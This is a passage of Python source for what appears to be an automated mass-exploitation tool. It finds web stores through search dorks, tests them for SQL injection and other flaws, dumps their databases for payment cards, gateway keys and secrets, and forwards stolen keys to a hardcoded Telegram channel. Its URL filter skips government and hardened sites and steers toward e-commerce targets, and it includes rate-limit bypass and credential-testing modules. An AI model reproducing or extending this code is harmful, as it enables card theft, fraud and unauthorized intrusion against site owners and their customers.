            OpenRedirectScanner(config=self.config)
            if getattr(self.config, "redirect_enabled", True)
            else None
        )
        self.crlf_scanner = (
            CRLFScanner(config=self.config)
            if getattr(self.config, "crlf_enabled", True)
            else None
        )
        # v5.0 Scanners
        self.xxe_scanner = XXEScanner(timeout=getattr(self.config, 'timeout', 15)) if HAS_XXE and getattr(self.config, 'xxe_enabled', True) else None
        self.jwt_scanner = JWTScanner(timeout=getattr(self.config, 'timeout', 15)) if HAS_JWT and getattr(self.config, 'jwt_enabled', True) else None
        self.graphql_scanner = GraphQLScanner(
            timeout=getattr(self.config, 'timeout', 15),
            check_mutation_rate_limit=getattr(self.config, 'graphql_check_mutation_rate_limit', True),
            check_email_enumeration=getattr(self.config, 'graphql_check_email_enumeration', True),
            check_auth_bruteforce=getattr(self.config, 'graphql_check_auth_bruteforce', True),
            check_unauth_creation=getattr(self.config, 'graphql_check_unauth_creation', True),
            check_mutation_flood=getattr(self.config, 'graphql_check_mutation_flood', True),
            probe_burst_rate_limit=getattr(self.config, 'graphql_probe_burst_rate_limit', 8),
            probe_burst_auth=getattr(self.config, 'graphql_probe_burst_auth', 8),
            probe_burst_flood=getattr(self.config, 'graphql_probe_burst_flood', 6),
        ) if HAS_GRAPHQL and getattr(self.config, 'graphql_enabled', True) else None
        self.deser_scanner = DeserScanner(timeout=getattr(self.config, 'timeout', 15)) if HAS_DESER and getattr(self.config, 'deser_enabled', True) else None
        self.prototype_scanner = PrototypePollutionScanner(config=self.config) if HAS_PROTOTYPE and getattr(self.config, 'prototype_enabled', True) else None
        self.smuggling_scanner = RequestSmugglingScanner(timeout=getattr(self.config, 'timeout', 15)) if HAS_SMUGGLING and getattr(self.config, 'smuggling_enabled', True) else None
        self.checkout_analyzer = CheckoutAnalyzer(config=self.config) if HAS_CHECKOUT and getattr(self.config, 'checkout_enabled', True) else None
        self.wayback_miner = WaybackMiner(timeout=getattr(self.config, 'timeout', 20)) if HAS_WAYBACK and getattr(self.config, 'wayback_enabled', True) else None
        self.domain_intel = DomainIntel(config=self.config) if HAS_DOMAIN_INTEL and getattr(self.config, 'domain_intel_enabled', True) else None

        # Rate Limit Bypass Engine (v7.0)
        self.ratelimit_bypass = None
        if HAS_RATELIMIT and getattr(self.config, 'ratelimit_bypass_enabled', True):
            self.ratelimit_bypass = RateLimitBypass(
                proxy_manager=self.proxy_manager,
                config=self.config,
            )
            logger.info("🚀 Rate limit bypass engine enabled")

        # API Fuzzer (v7.0)
        self.api_fuzzer = None
        if HAS_API_FUZZER and getattr(self.config, 'api_fuzzer_enabled', True):
            self.api_fuzzer = APIFuzzer(
                proxy_manager=self.proxy_manager,
                config=self.config,
            )
            logger.info("🔍 API fuzzer enabled (endpoint discovery + auth bypass + IDOR + param fuzz)")

        # ───── v9.11 New Scanners ─────
        self.cmdi_scanner = CommandInjectionScanner(config=self.config) if HAS_CMDI and getattr(self.config, 'cmdi_enabled', True) else None
        self.upload_scanner = FileUploadScanner(config=self.config) if HAS_UPLOAD_SCAN and getattr(self.config, 'upload_scan_enabled', True) else None
        self.idor_scanner = IDORScanner(config=self.config) if HAS_IDOR and getattr(self.config, 'idor_enabled', True) else None
        self.takeover_scanner = SubdomainTakeoverScanner(config=self.config) if HAS_TAKEOVER and getattr(self.config, 'subtakeover_enabled', True) else None
        self.cloud_misconfig_scanner = CloudMisconfigScanner(config=self.config) if HAS_CLOUD_MISCONFIG and getattr(self.config, 'cloud_misconfig_enabled', True) else None
        # NOTE: credential_tester is already initialized at line ~870 with full reporter+db.
        # Reuse self.credential_tester instead of creating a duplicate lightweight instance.
        self.cred_tester = self.credential_tester if self.credential_tester else (
            CredentialTester(config=self.config) if HAS_CRED_TESTER and getattr(self.config, 'credential_test_enabled', True) else None
        )

        # Deep Site Scanner for payment/donation sites
        self.deep_site_scanner = DeepSiteScanner(config=self.config)

        _v911_scanners = [self.cmdi_scanner, self.upload_scanner, self.idor_scanner,
                          self.takeover_scanner, self.cloud_misconfig_scanner, self.cred_tester]
        _v911_count = sum(1 for s in _v911_scanners if s)
        if _v911_count:
            logger.info(f"🛡️ v9.11 scanners enabled: {_v911_count}/6 (cmdi/upload/idor/takeover/cloud/cred)")

        # Scheduled scan state (v9.11)
        self._scheduled_tasks: Dict[str, asyncio.Task] = {}

        # Memory monitor (v5.0)
        self.memory_monitor = MemoryMonitor(
            max_rss_mb=getattr(self.config, 'max_memory_mb', 768)
        )

        _all_scanners = [
            self.xss_scanner, self.ssti_scanner, self.nosql_scanner,
            self.lfi_scanner, self.ssrf_scanner, self.cors_scanner,
            self.redirect_scanner, self.crlf_scanner,
            self.xxe_scanner, self.jwt_scanner, self.graphql_scanner,
            self.deser_scanner, self.prototype_scanner, self.smuggling_scanner,
            self.cmdi_scanner, self.upload_scanner, self.idor_scanner,
        ]
        _ext_count = sum(1 for s in _all_scanners if s)
        _v5_extras = sum(1 for s in [self.checkout_analyzer, self.wayback_miner, self.domain_intel,
                                     self.takeover_scanner, self.cloud_misconfig_scanner, self.cred_tester] if s)
        if _ext_count:
            logger.info(
                f"🎯 Vuln scanners enabled: {_ext_count}/17 | Extras: {_v5_extras}/6 (checkout/wayback/intel/takeover/cloud/cred)"
            )

    def _init_auto_dumper(self):
        """Initialize auto dumper orchestrator and Mady Bot feeder."""
        # Auto Dumper — unified dump orchestrator (v3.18)
        self.auto_dumper = None
        if getattr(self.config, "auto_dump_enabled", True):
            self.auto_dumper = AutoDumper(
                config=self.config,
                dumper=self.dumper,
                union_dumper=self.union_dumper,
                oob_injector=self.oob_injector,
                reporter=self.reporter,
                db=self.db,
                key_validator=self.key_validator,
                secret_extractor=self.secret_extractor,
            )
            self.dump_parser = DumpParser()  # Standalone dump parser for external files
            logger.info(
                "📦 Auto Dumper v1.0 enabled (inject → dump → parse → report pipeline)"
            )

        # SkyBin Dashboard Feeder — posts findings to missnull.me paste board
        # v14.1: DISABLED — user no longer maintains skybin setup
        self.skybin_feeder = None
        if getattr(self.config, 'skybin_feed', False):
            try:
                self.skybin_feeder = SkyBinFeeder(
                    SkyBinFeederConfig(
                        enabled=True,
                        api_url=getattr(self.config, 'skybin_api_url', 'http://127.0.0.1:8082'),
                    )
                )
                logger.info(
                    "🌐 SkyBin dashboard feeder enabled (findings → missnull.me)"
                )
            except Exception as e:
                logger.warning(f"SkyBin feeder init failed: {e}")

        # Mady Bot Feeder — gateway/API keys → channel (where Mady picks them up)
        # Regular reports → channel via TelegramReporter (all dorker output)
        self.mady_feeder = None
        if getattr(self.config, "mady_bot_feed", True):
            try:
                self.mady_feeder = MadyFeeder(
                    MadyFeederConfig(
                        enabled=True,
                        mady_path=getattr(
                            self.config,
                            "mady_bot_path",
                            "/home/null/Desktop/Mady7.0.2/Mady_Version7.0.0",
                        ),
                        telegram_enabled=True,
                        bot_token=self.config.telegram_bot_token,
                        feed_chat_ids=[],  # No extra DMs — Mady is in the channel
                        mady_bot_chat_id="",  # Bots can't DM bots — we use the channel
                        feed_channel_id=getattr(
                            self.config, "mady_feed_channel_id", "-1003720958643"
                        ),
                    )
                )
                logger.info(
                    "🤖 Mady Bot feeder enabled (gateway/API → channel, disk + Telegram)"
                )
            except Exception as e:
                logger.warning(f"Mady Bot feeder init failed: {e}")

    def _init_memory_state(self):
        """Initialize in-memory state, error tracking, concurrency controls, and caches."""
        # In-memory state (synced to DB)
        self.seen_domains: Set[str] = set()
        self.seen_urls: Set[str] = set()
        self.vulnerable_urls: List[Dict] = []
        self.found_gateways: List[Dict] = []
        self.found_secrets: List[Dict] = []
        self.found_cards: List[Dict] = []
        self.cycle_count = 0
        self.urls_scanned = 0
        self.start_time = None

        # ── Advanced error tracking ──
        self._error_counts: Dict[str, int] = {}  # category → count
        self._error_samples: Dict[str, str] = {}  # category → last sample message
        self._cycle_errors: int = 0               # errors in current cycle
        self._total_errors: int = 0               # lifetime errors
        self._last_error_time: Optional[str] = None

        # Concurrency controls
        self._url_semaphore = asyncio.Semaphore(self.config.concurrent_url_limit)

        # Shared HTTP session for URL processing (high-concurrency connection pool)
        self._shared_session = None
        self._session_lock = asyncio.Lock()  # C1 fix: protect lazy session creation

        # H1 fix: Pre-init lazy attrs to avoid hasattr races
        self._domain_timeout_cooldown: Dict[str, float] = {}
        self._profiled_domains: set = set()

        # Soft-404 fingerprints per domain (M6: capped at 10k domains)
        self._soft404_cache: Dict[str, str] = {}
        self._SOFT404_MAX = 10_000

        # Content hash dedup (in-memory cache, backed by DB) (M5: capped at 100k)
        self._content_hashes: Set[str] = set()
        self._CONTENT_HASH_MAX = 100_000

        # v7.0 C.4: Endpoint fingerprint dedup — same host+path+param_names = same endpoint
        self._endpoint_fps: Set[str] = set()
        self._ENDPOINT_FP_MAX = 100_000  # v10h.2: halved from 200k to cut peak RAM usage

        # Report group forwarding (set via /setgroup)
        self._report_chat_id: Optional[int] = None

        # Hourly export directory
        self._export_dir = os.path.join(os.path.dirname(__file__), "exports")
        os.makedirs(self._export_dir, exist_ok=True)
        self._last_export_time: Optional[datetime] = None
        self._export_counter = 0
        self._hits_since_export = 0
        self._auto_export_threshold = 50  # Auto-export every N hits

    def _init_phase1(self):
        """Initialize Phase 1 integration bridge (async components initialized in start())."""
        self.phase1_bridge = None
        self.phase1_status = None
        if HAS_PHASE1 and self.config.phase1_enabled:
            try:
                # Phase 1 bridge will be fully initialized asynchronously in start()
                # Here we just set up the placeholder and verify config
                logger.info(
                    f"[INIT] Phase 1 bridge will initialize on startup "
                    f"(browser={self.config.phase1_browser_workers} workers, "
                    f"google_search={self.config.phase1_google_search_enabled}, "
                    f"async_queue={self.config.phase1_async_queue_workers} workers)"
                )
            except Exception as e:
                logger.warning(f"Phase 1 initialization failed: {e}")
        else:
            if not HAS_PHASE1:
                logger.debug("Phase 1 not installed")
            elif not self.config.phase1_enabled:
                logger.debug("Phase 1 disabled in config")

    def _init_phase2(self):
        """Initialize Phase 2 integration bridge (Celery + Redis distributed tasks)."""
        self.phase2_bridge = None
        self.phase2_status = None
        if HAS_PHASE2 and self.config.phase2_enabled:
            try:
                # Phase 2 bridge will be fully initialized asynchronously in start()
                # Here we just set up the placeholder and verify config
                logger.info(
                    f"[INIT] Phase 2 bridge will initialize on startup "
                    f"(redis={self.config.redis_host}:{self.config.redis_port}, "
                    f"workers={self.config.celery_worker_concurrency}, "
                    f"queues={self.config.celery_priority_queues})"
                )
            except Exception as e:
                logger.warning(f"Phase 2 initialization failed: {e}")
        else:
            if not HAS_PHASE2:
                logger.debug("Phase 2 not installed")
            elif not self.config.phase2_enabled:
                logger.debug("Phase 2 disabled in config")

    def hot_reload(self) -> dict:
        """Hot-reload scanner modules without restarting the pipeline.

        Reloads: secret_extractor, js_analyzer, cookie_hunter, dork_generator,
                 mady_feeder, ecommerce_checker, key_validator

        Returns dict with reload status for each module.
        """
        global \
            MadyFeeder, \
            MadyFeederConfig, \
            feed_to_mady, \
            feed_to_mady_async, \
            get_feeder
        global KeyValidator, KeyValidation
        global JSBundleAnalyzer, JSAnalysisResult, analyze_js_bundles
        global ExtractedSecret
        results = {}

        # Modules to reload and their pipeline attribute + class to re-instantiate
        reload_targets = [
            ("secret_extractor", "secret_extractor", "SecretExtractor"),
            (
                "js_analyzer",
                None,
                None,
            ),  # Module-level patterns, no instance to replace
            ("cookie_hunter", "cookie_hunter", "CookieHunter"),
            ("dork_generator", "generator", "DorkGenerator"),
            ("mady_feeder", None, None),
            ("ecommerce_checker", "ecom_checker", "EcommerceChecker"),
            ("key_validator", None, None),
        ]

        for module_name, attr_name, class_name in reload_targets:
            try:
                if module_name in sys.modules:
                    mod = importlib.reload(sys.modules[module_name])
                    results[module_name] = "✅ reloaded"
                    logger.info(f"[HotReload] Reloaded {module_name}")
                else:
                    results[module_name] = "⏭ not loaded"
                    continue

                # Re-instantiate pipeline components with fresh classes
                if attr_name and class_name and hasattr(self, attr_name):
                    cls = getattr(mod, class_name)
                    if module_name == "secret_extractor":
                        self.secret_extractor = cls(
                            timeout=self.config.secret_timeout,
                            max_concurrent=self.config.secret_max_concurrent,
                        )
                        ExtractedSecret = mod.ExtractedSecret
                    elif module_name == "cookie_hunter" and self.cookie_hunter:
                        self.cookie_hunter = cls(
                            config=self.config,
                            reporter=self.reporter,
                            db=self.db,
                            proxy_manager=self.proxy_manager,
                        )
                    elif module_name == "dork_generator":
                        self.generator = cls(
                            params_dir=self.config.params_dir,
                            custom_dork_file=self.config.custom_dork_file,
                        )
                    elif module_name == "ecommerce_checker" and self.ecom_checker:
                        self.ecom_checker = cls(
                            config=self.config,
                            reporter=self.reporter,
                            db=self.db,
                            proxy_manager=self.proxy_manager,
                        )
                    results[module_name] += f" + {class_name} re-init"

                # Rebind module-level imports for modules without pipeline instances
                elif module_name == "mady_feeder":
                    MadyFeeder = mod.MadyFeeder
                    MadyFeederConfig = mod.MadyFeederConfig
                    feed_to_mady = mod.feed_to_mady
                    feed_to_mady_async = mod.feed_to_mady_async
                    get_feeder = mod.get_feeder
                    results[module_name] += " + globals rebound"
                elif module_name == "key_validator":
                    KeyValidator = mod.KeyValidator
                    KeyValidation = mod.KeyValidation
                    # Re-create key_validator instance with fresh class
                    if getattr(self, 'key_validator', None) is not None:
                        self.key_validator = KeyValidator(
                            config=self.config,
                            reporter=self.reporter,
                            db=self.db,
                        )
                        results[module_name] += " + KeyValidator re-init"
                    else:
                        results[module_name] += " + globals rebound"
                elif module_name == "js_analyzer":
                    # Rebind imported names so call sites use fresh code
                    JSBundleAnalyzer = mod.JSBundleAnalyzer
                    JSAnalysisResult = mod.JSAnalysisResult
                    analyze_js_bundles = mod.analyze_js_bundles
                    results[module_name] += " + globals rebound"

            except Exception as e:
                results[module_name] = f"❌ {e}"
                logger.error(f"[HotReload] Failed to reload {module_name}: {e}")

        logger.info(f"[HotReload] Complete: {results}")
        return results

    def _load_proxies(self) -> List[str]:
        """Load proxies from file."""
        if not self.config.use_proxies:
            return []
        try:
            if os.path.exists(self.config.proxy_file):
                with open(self.config.proxy_file) as f:
                    proxies = [
                        line.strip()
                        for line in f
                        if line.strip() and not line.startswith("#")
                    ]
                logger.info(f"Loaded {len(proxies)} proxies")
                return proxies
        except Exception as e:
            logger.error(f"Failed to load proxies: {e}")
        return []

    def _load_state(self):
        """Load previous run state from SQLite (with JSON fallback migration)."""
        try:
            # Migrate from old JSON files if they exist and DB is empty
            if self.db.get_seen_domain_count() == 0:
                imported = self.db.import_from_json_files(
                    seen_file=self.config.seen_domains_file,
                    vuln_file=self.config.vulnerable_urls_file,
                    gateway_file=self.config.gateway_keys_file,
                )
                if imported > 0:
                    logger.info(f"Migrated {imported} records from JSON to SQLite")

            # Load from DB
            self.seen_domains = self.db.get_seen_domains()
            self.vulnerable_urls = self.db.get_vulnerable_urls(limit=1000)
            self.found_gateways = self.db.get_gateway_keys(limit=1000)
        except DatabaseError as e:
            logger.error(f"Database error loading core state: {e}")
            self.seen_domains = set()
            self.vulnerable_urls = []
            self.found_gateways = []
        except Exception as e:
            logger.error(f"Unexpected error loading core state: {e}")
            self.seen_domains = set()
            self.vulnerable_urls = []
            self.found_gateways = []

        # v7.1: Restore endpoint fingerprints from DB (survive restarts)
        try:
            self._endpoint_fps = self.db.load_endpoint_fingerprints(
                max_age_days=self.config.dedup_ttl_days
            )
            logger.info(f"Restored {len(self._endpoint_fps)} endpoint fingerprints from DB")
        except DatabaseError as e:
            logger.warning(f"Database error loading endpoint fingerprints: {e}")
            self._endpoint_fps = set()
        except Exception as e:
            logger.debug(f"Could not load endpoint fingerprints: {e}")
            self._endpoint_fps = set()

        # v7.1: Load user-blocked domains and WAF-banned domains
        try:
            self._user_blocked_domains = self.db.get_blocked_domains()
            self._waf_banned_domains = self.db.get_all_waf_banned_domains()
            logger.info(f"Loaded {len(self._user_blocked_domains)} blocked domains, "
                       f"{len(self._waf_banned_domains)} WAF-banned domains")
        except DatabaseError as e:
            logger.warning(f"Database error loading blocked/banned domains: {e}")
            self._user_blocked_domains = set()
            self._waf_banned_domains = set()
        except Exception as e:
            logger.debug(f"Could not load blocked/banned domains: {e}")
            self._user_blocked_domains = set()
            self._waf_banned_domains = set()

        logger.info(
            f"Loaded state: {len(self.seen_domains)} domains, "
            f"{len(self.vulnerable_urls)} vulns, {len(self.found_gateways)} gateways"
        )

    def _save_state(self):
        """Save current state — mostly handled by DB now, but keep JSON backcompat."""
        try:
            # v7.1: Persist endpoint fingerprints to DB
            if self._endpoint_fps:
                self.db.save_endpoint_fingerprints(self._endpoint_fps)
                logger.info(f"Persisted {len(self._endpoint_fps)} endpoint fingerprints to DB")
        except DatabaseError as e:
            logger.error(f"Database error saving endpoint fingerprints: {e}")
        except Exception as e:
            logger.debug(f"Failed to save endpoint fingerprints: {e}")

        try:
            # Also write JSON files for backward compatibility
            with open(self.config.seen_domains_file, "w") as f:
                for domain in self.seen_domains:
                    f.write(domain + "\n")

            if self.vulnerable_urls:
                with open(self.config.vulnerable_urls_file, "w") as f:
                    json.dump(self.vulnerable_urls[-500:], f, indent=2)

            if self.found_gateways:
                with open(self.config.gateway_keys_file, "w") as f:
                    json.dump(self.found_gateways[-500:], f, indent=2)
        except OSError as e:
            logger.error(f"I/O error saving state files: {e}")
        except Exception as e:
            logger.error(f"Failed to save state: {e}")

    def _should_skip_url(self, url: str) -> bool:
        """Check if URL should be skipped."""
        try:
            parsed = urlparse(url)
            domain = parsed.netloc.lower()

            # O(k) skip check via frozenset suffix matching (k = domain depth)
            if self.config.should_skip_domain(domain):
                return True

            # v7.1: Check user-blocked and WAF-banned domains (in-memory sets)
            _bare_domain = domain.split(":")[0]
            if hasattr(self, '_user_blocked_domains') and _bare_domain in self._user_blocked_domains:
                return True
            if hasattr(self, '_waf_banned_domains') and _bare_domain in self._waf_banned_domains:
                return True

            # ── v6.1: Auto-skip popular/hardened domain patterns ──
            # Catch entire categories without listing every subdomain

            # Korean government portals (*.go.kr) — always hardened
            if '.go.kr' in domain:
                return True

            # Korean academic/research (*.ac.kr, *.re.kr) — never injectable
            if '.ac.kr' in domain or '.re.kr' in domain:
                return True

            # Government domains globally (catches most gov sites)
            _gov_tlds = ('.gov.', '.gov', '.mil.', '.mil')
            for gt in _gov_tlds:
                if domain.endswith(gt) or gt + '.' in domain:
                    # But allow .gov TLDs that end with country codes (some have shops)
                    # Only skip pure .gov, .gov.XX patterns
                    if gt in domain:
                        return True

            # Academic domains (.ac.*, .edu.*)
            if '.ac.' in domain or '.edu.' in domain or domain.endswith('.edu'):
                return True

            # ALL Shopify domains — managed SaaS, no SQLi possible
            # *.myshopify.com = stores, *.shopify.com = platform, shopify.dev = docs
            if 'myshopify.com' in domain or domain.endswith('.shopify.com') or domain == 'shopify.com' or domain == 'shopify.dev':
                return True

            # v10f: Other managed SaaS platforms — no SQLi possible
            _saas_domains = (
                '.squarespace.com', '.wixsite.com', '.wix.com',
                '.webflow.io', '.netlify.app', '.vercel.app',
                '.herokuapp.com', '.azurewebsites.net',
                '.firebaseapp.com', '.web.app',
                '.bigcartel.com', '.ecwid.com',
            )
            if any(domain.endswith(sd) for sd in _saas_domains):
                return True

            # Google subdomains (support, cloud, developers, etc.)
            if domain.endswith('.google.com') and not domain.startswith('www.'):
                return True

            # Microsoft subdomains
            if domain.endswith('.microsoft.com'):
                return True

            # Amazon subdomains (not marketplace sellers)
            if domain.endswith('.amazon.com') and domain != 'www.amazon.com':
                return True

            # URL path pattern filtering (for card mode — skip blog/article/news/doc URLs)
            _skip_path_patterns = getattr(self.config, 'skip_url_path_patterns', [])
            if _skip_path_patterns:
                path_q = (parsed.path + '?' + (parsed.query or '')).lower()
                for pat in _skip_path_patterns:
                    if pat in path_q:
                        return True

            path_lower = parsed.path.lower()

            # ── Skip static assets / CDN / never-injectable resources ──
            # v11: Removed .json and .xml — these are often dynamic API endpoints
            # (e.g., /api/products.json?id=5, /data/export.xml?category=3)
            _static_exts = (
                '.css', '.js', '.jpg', '.jpeg', '.png', '.gif', '.svg',
                '.ico', '.woff', '.woff2', '.ttf', '.eot', '.otf',
                '.mp3', '.mp4', '.avi', '.mov', '.wmv', '.webm',
                '.pdf', '.doc', '.docx', '.xls', '.xlsx', '.ppt',
                '.zip', '.rar', '.tar', '.gz', '.7z', '.bz2',
                '.rss', '.atom', '.txt', '.csv',
                '.map', '.webp', '.avif', '.bmp', '.tiff',
            )
            if any(path_lower.endswith(ext) for ext in _static_exts):
                return True

            # ── Skip known hardened CMS / framework endpoints that never yield SQLi ──
            _hardened_paths = (
                '/wp-login.php', '/wp-cron.php', '/xmlrpc.php',
                '/wp-admin/', '/wp-includes/', '/wp-json/wp/v2/posts',
                '/administrator/', '/admin/login', '/user/login',
                '/robots.txt', '/favicon.ico',
                # v11: Removed '/sitemap.xml' — now mined for parameterized URLs
                '/.well-known/', '/manifest.json', '/service-worker.js',
                '/cdn-cgi/', '/captcha', '/recaptcha',
                '/api/v1/health', '/api/health', '/healthcheck',
                '/graphql',  # GraphQL has its own injection surface, not param-based
            )
            for hp in _hardened_paths:
                if path_lower.startswith(hp) or hp in path_lower:
                    return True

            # ── Skip CDN / static-asset subdomains ──
            _cdn_patterns = (
                'cdn.', 'static.', 'assets.', 'img.', 'images.',
                'media.', 'fonts.', 'js.', 'css.', 's3.amazonaws.com',
                'cloudfront.net', 'akamaized.net', 'fastly.net',
                'azureedge.net', 'googleusercontent.com', 'gstatic.com',
                'cdnjs.cloudflare.com', 'unpkg.com', 'jsdelivr.net',
                # v10f: Additional CDN / managed hosting never worth scanning
                'storage.googleapis.com', 'blob.core.windows.net',
                'digitaloceanspaces.com', 'r2.cloudflarestorage.com',
                'imgix.net', 'twimg.com', 'fbcdn.net',
            )
            if any(domain.startswith(pat) or pat in domain for pat in _cdn_patterns):
                return True

            # v10e: In cards-only mode, only skip obviously static file URLs.
            # The downstream _is_store_relevant() handles store-relevance
            # filtering, so we don't need aggressive param/ext checks here
            # (the old check killed ~95% of URLs, causing 8-10 sites/hour).
            # We still block known-static extensions to avoid wasting time.

            # ── Skip URLs where ALL param values look non-injectable ──
            # (e.g. ?utm_source=google&utm_medium=cpc — pure tracking)
            if parsed.query:
                param_names = set(p.split('=')[0].lower() for p in parsed.query.split('&') if '=' in p)
                if param_names and param_names.issubset(_TRACKING_ONLY_PARAMS):
                    return True
                # v10f: Skip URLs where ALL params are useless for injection
                # (e.g. ?hl=en&theme=dark — display/locale params, no DB interaction)
                if param_names and param_names.issubset(_USELESS_INJECTION_PARAMS):
                    return True

            # Skip search engine redirect/tracking URLs (common patterns)
            _redirect_patterns = (
                "/click/", "/redirect", "/r/", "/url?", "/search?",
                "/aclk?", "/pagead/", "/adurl=",
            )
            for pat in _redirect_patterns:
                if pat in path_lower or pat in (parsed.query or ""):
                    # Only skip if the domain itself is a search engine
                    _se_domains = (
                        "aol.com", "yahoo.com", "bing.com", "google.com",
                        "duckduckgo.com", "yandex.", "ask.com", "dogpile.com",
                        "naver.com", "brave.com",
                    )
                    if any(se in domain for se in _se_domains):
                        return True

            # Circuit breaker check
            if self.db.is_domain_blocked(domain):
                logger.debug(f"Domain {domain} is circuit-broken, skipping")
                return True

            return False
        except DatabaseError:
            # DB failure checking domain — skip to be safe
            return True
        except Exception:
            return True

    def _is_store_relevant(self, url: str) -> bool:
        """Check if URL is likely a store/e-commerce site (for cards_only mode).
        Returns True if the URL should be processed, False if it should be skipped."""
        try:
            parsed = urlparse(url)
            domain = parsed.netloc.lower()
            path_q = (parsed.path + '?' + (parsed.query or '')).lower()
            full = domain + path_q

            # ── REJECT: known non-store TLDs / institutional domains ──
            _non_store_tlds = (
                '.gov', '.edu', '.mil',
            )
            # Check domain parts (e.g. revenue.ky.gov → .gov)
            for tld in _non_store_tlds:
                if domain.endswith(tld) or (tld + '.') in domain:
                    return False

            _non_store_domains = (
                'wikipedia.org', 'wikidata.org', 'wikimedia.org',
                'stackoverflow.com', 'stackexchange.com', 'github.com',
                'gitlab.com', 'bitbucket.org', 'reddit.com',
                'quora.com', 'medium.com', 'linkedin.com',
                'facebook.com', 'twitter.com', 'instagram.com',
                'youtube.com', 'tiktok.com', 'pinterest.com',
                'archive.org', 'arxiv.org', 'researchgate.net',
                'slideshare.net', 'scribd.com', 'academia.edu',
                'wipo.int', 'who.int', 'un.org', 'nasa.gov',
                'w3.org', 'ietf.org', 'ieee.org',
                'nytimes.com', 'bbc.com', 'cnn.com', 'reuters.com',
                'theguardian.com', 'washingtonpost.com',
                'weather.com', 'imdb.com', 'rottentomatoes.com',
                # v4.2.2: SEO/tutorial/paste/doc noise
                'paste2.org', 'pastebin.com', 'pdfcoffee.com',
                'scribd.com', 'issuu.com', 'slideshare.net',
                'quickcreator.io', 'russianblogs.com', 'arimetrics.com',
                'techvomit.net', 'cybersecpadawan.com',
                'freelancer.com', 'upwork.com', 'fiverr.com',
                'php.net', 'python.org', 'oracle.com', 'java.com',
                'w3schools.com', 'tutorialspoint.com', 'geeksforgeeks.org',
                'freecodecamp.org', 'dev.to', 'hackernoon.com',
                'exploit-db.com', 'portswigger.net', 'acunetix.com',
                'owasp.org', 'invicti.com', 'rapid7.com',
                'navercorp.com', 'naver.com', 'daum.net',
                'g2.com', 'capterra.com', 'trustradius.com',
                'semrush.com', 'ahrefs.com', 'moz.com',
                'producthunt.com', 'alternativeto.net',
                'sourceforge.net', 'softpedia.com',
                # v4.2.2e: dictionary/reference sites
                'merriam-webster.com', 'thefreedictionary.com',
                'dictionary.com', 'thesaurus.com', 'wiktionary.org',
                'dictionary.cambridge.org', 'collinsdictionary.com',
                'urbandictionary.com', 'oxfordlearnersdictionaries.com',
                # v4.2.2e: SQL/BI/analytics sites
                'sisense.com', 'tableau.com', 'looker.com',
                'sqlshack.com', 'sqlservertutorial.net', 'sqlzoo.net',
                'learnsql.com', 'sqlbolt.com', 'metabase.com',
                # v4.2.2e: SEO/dork aggregator sites
                'google-dorking.com', 'intelx.io', 'rbcafe.com',
                'blog.inurl.com.br', 'googleguide.com',
                'link-assistant.com', 'seo-kompaniya.ru',
                # v4.2.2e: Chinese Q&A/social
                'zhihu.com', 'csdn.net', 'jianshu.com', 'cnblogs.com',
                # v4.2.2f: CMS homepages / hosting providers / commodity sites
                'abantecart.com', 'oilprice.com', 'interserver.net',
                'hostpapa.com', 'bluehost.com', 'godaddy.com',
                'siteground.com', 'dreamhost.com', 'a2hosting.com',
                'hostgator.com', 'inmotionhosting.com',
            )
            for nd in _non_store_domains:
                if nd in domain:
                    return False

            # ── ACCEPT: known e-commerce platforms (always store) ──
            _ecommerce_platforms = (
                'shopify', 'bigcommerce', 'woocommerce', 'magento',
                'prestashop', 'opencart', 'oscommerce', 'zencart',
                'cubecart', 'virtuemart', 'xcart', 'cscart',
                'nopcommerce', 'shopware', 'abantecart', 'tomatocart',
                'litecart', 'loadedcommerce', 'whmcs', 'ecwid',
                'volusion', '3dcart', 'squarespace', 'weebly',
                'storenvy', 'bigcartel', 'gumroad', 'selz',
                'snipcart', 'foxycart', 'sendowl', 'paddle',
                'lemonstand', 'miva', 'pinnacle',
            )
            for ep in _ecommerce_platforms:
                if ep in domain:
                    return True

            # ── ACCEPT: store signals in URL path/params/domain ──
            _store_signals = (
                'shop', 'store', 'cart', 'checkout', 'product',
                'catalog', 'buy', 'purchase', 'order', 'basket',
                'payment', 'pay', 'merchant', 'ecommerce', 'e-commerce',
                'item', 'goods', 'price', 'pricing', 'add-to-cart',
                'addtocart', 'wishlist', 'shipping', 'delivery',
                'invoice', 'billing', 'subscribe', 'subscription',
                'account/order', 'my-orders', 'myorders',
                'customer', 'buyer', 'vendor', 'marketplace',
                'boutique', 'outlet', 'retail', 'wholesale',
                'inventory', 'stock', 'sku', 'barcode',
                'coupon', 'discount', 'promo', 'voucher', 'gift-card',
                'giftcard', 'loyalty', 'rewards',
                # CMS store paths
                '/wp-content/plugins/woocommerce',
                '/modules/ps_', '/classes/shop',
                # ASP store patterns
                'productdetails', 'itemdetail', 'shopdetail',
                'prodlist', 'catlist', 'viewcart', 'viewbasket',
                'shoppingcart', 'minicart',
                # API store patterns
                '/api/products', '/api/cart', '/api/orders',
                '/api/checkout', '/api/catalog',
            )
            for sig in _store_signals:
                if sig in full:
                    return True

            # ── ACCEPT: numeric product-style params (id=123, pid=5, product_id=42) ──
            _product_params = (
                'product_id', 'productid', 'prod_id', 'prodid',
                'item_id', 'itemid', 'goods_id', 'goodsid',
                'category_id', 'catid', 'cat_id', 'catalog_id',
                'sku', 'barcode', 'upc',
            )
            if parsed.query:
                for pp in _product_params:
                    if pp in parsed.query.lower():
                        return True

            # ── ACCEPT: domain contains store-like words ──
            _domain_store_words = (
                'shop', 'store', 'mart', 'buy', 'deal', 'sale',
                'market', 'trade', 'mall', 'bazaar', 'emporium',
                'boutique', 'outlet', 'retail', 'wholesale',
                'supply', 'supplies', 'parts', 'depot', 'warehouse',
                'pharmacy', 'pharma', 'drug', 'beauty', 'cosmetic',
                'jewel', 'fashion', 'cloth', 'shoe', 'wear',
                'electronics', 'gadget', 'tech', 'computer',
                'furniture', 'decor', 'home', 'garden', 'hardware',
                'toys', 'games', 'sport', 'fitness', 'nutrition',
                'supplement', 'organic', 'natural', 'pet', 'food',
                'grocery', 'wine', 'liquor', 'beer', 'vape',
                'flower', 'gift', 'craft', 'art', 'book',
                'auto', 'motor', 'tire', 'bicycle',
            )
            # Check domain name segments (split on dots and hyphens)
            domain_parts = re.split(r'[.\-]', domain)
            for part in domain_parts:
                for word in _domain_store_words:
                    if word in part:
                        return True

            # ── ACCEPT: any URL with query parameters ──
            # v4.2.1: Dorks already target SQLi/e-commerce patterns, so any URL
            # that made it through the search engine with params is worth testing.
            # The SQLi scanner will determine injectability; the dumper will find cards.
            if parsed.query:
                return True

            # ── ACCEPT: classic injectable file extensions (even without params) ──
